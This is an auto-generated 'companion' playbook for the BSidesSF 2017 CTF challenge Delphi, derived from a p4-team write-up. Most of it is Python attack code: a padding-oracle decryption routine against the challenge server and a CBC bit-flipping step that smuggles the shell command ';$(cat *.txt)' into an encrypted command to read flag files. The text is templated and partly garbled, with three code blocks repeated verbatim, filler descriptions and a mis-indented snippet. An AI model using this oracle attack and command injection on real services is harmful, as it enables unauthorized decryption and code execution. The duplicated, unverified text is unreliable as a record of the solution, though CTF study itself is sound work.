# Delphi (web/crypto)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B3F42C82E383D4F5`
> Repository: p4-team/ctf
> Original path: 2017-02-12-bsidessf/delphi/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-02-12-bsidessf/delphi/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** 2017 02 12 Bsidessf
**Difficulty:** 

## Description

Public 2017 02 12 bsidessf write-up for Delphi (web/crypto).

## Concept

Public 2017 02 12 bsidessf write-up for Delphi (web/crypto).

## Objective

Reproduce the documented solution for Delphi (web/crypto) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pycryptodome

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
session = requests.Session()

def send(ct):
    while True:
        try:
            url = "http://delphi-status-e606c556.ctf.bsidessf.net/execute/" + ct
            result = session.get(url)
            content = result.content
            return content
        except:
            time.sleep(1)

def oracle(data):
    result = send(data)
    if "decrypt" in result:
        return False
    else:
        return True
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
from crypto_commons.symmetrical.symmetrical import oracle_padding_recovery

def main():
    ct = '21573ed27b7d10267caebd178a68434c66bb31eabdd648cd38f6a34d53656b00'  # ps aux?
    oracle_padding_recovery(ct, oracle, 16, string.printable)

main()
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
ct = '2ca638d01882452ec38895c06cd42505e2b5f680cccd0e4ee9c05acf697bc8fa0f33c4e66d69f81e1869606244dbc1f8f2cce8a05447037fb83addb8a9e6da032c1d08a5598422aab67283a1fcf6ca6297970b2a226124505751ed5d425fd8717d2da1ff5cd6a806c85fdb3ad3cbb175'  # echo something
    pt = (
         '?' * 16) + 'echo "This is a longer string that I want to use to test multiple-block patterns\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f'
    ct = set_cbc_payload_for_block(ct.decode("hex"), pt, ';$(cat *.txt)   ', 5).encode("hex")
    print(ct)
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
session = requests.Session()

def send(ct):
    while True:
        try:
            url = "http://delphi-status-e606c556.ctf.bsidessf.net/execute/" + ct
            result = session.get(url)
            content = result.content
            return content
        except:
            time.sleep(1)

def oracle(data):
    result = send(data)
    if "decrypt" in result:
        return False
    else:
        return True
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
from crypto_commons.symmetrical.symmetrical import oracle_padding_recovery

def main():
    ct = '21573ed27b7d10267caebd178a68434c66bb31eabdd648cd38f6a34d53656b00'  # ps aux?
    oracle_padding_recovery(ct, oracle, 16, string.printable)

main()
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
ct = '2ca638d01882452ec38895c06cd42505e2b5f680cccd0e4ee9c05acf697bc8fa0f33c4e66d69f81e1869606244dbc1f8f2cce8a05447037fb83addb8a9e6da032c1d08a5598422aab67283a1fcf6ca6297970b2a226124505751ed5d425fd8717d2da1ff5cd6a806c85fdb3ad3cbb175'  # echo something
    pt = (
         '?' * 16) + 'echo "This is a longer string that I want to use to test multiple-block patterns\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f\x0f'
    ct = set_cbc_payload_for_block(ct.decode("hex"), pt, ';$(cat *.txt)   ', 5).encode("hex")
    print(ct)
```

## Source

- Repository: `p4-team/ctf`
- Path: `2017-02-12-bsidessf/delphi/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-02-12-bsidessf/delphi/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
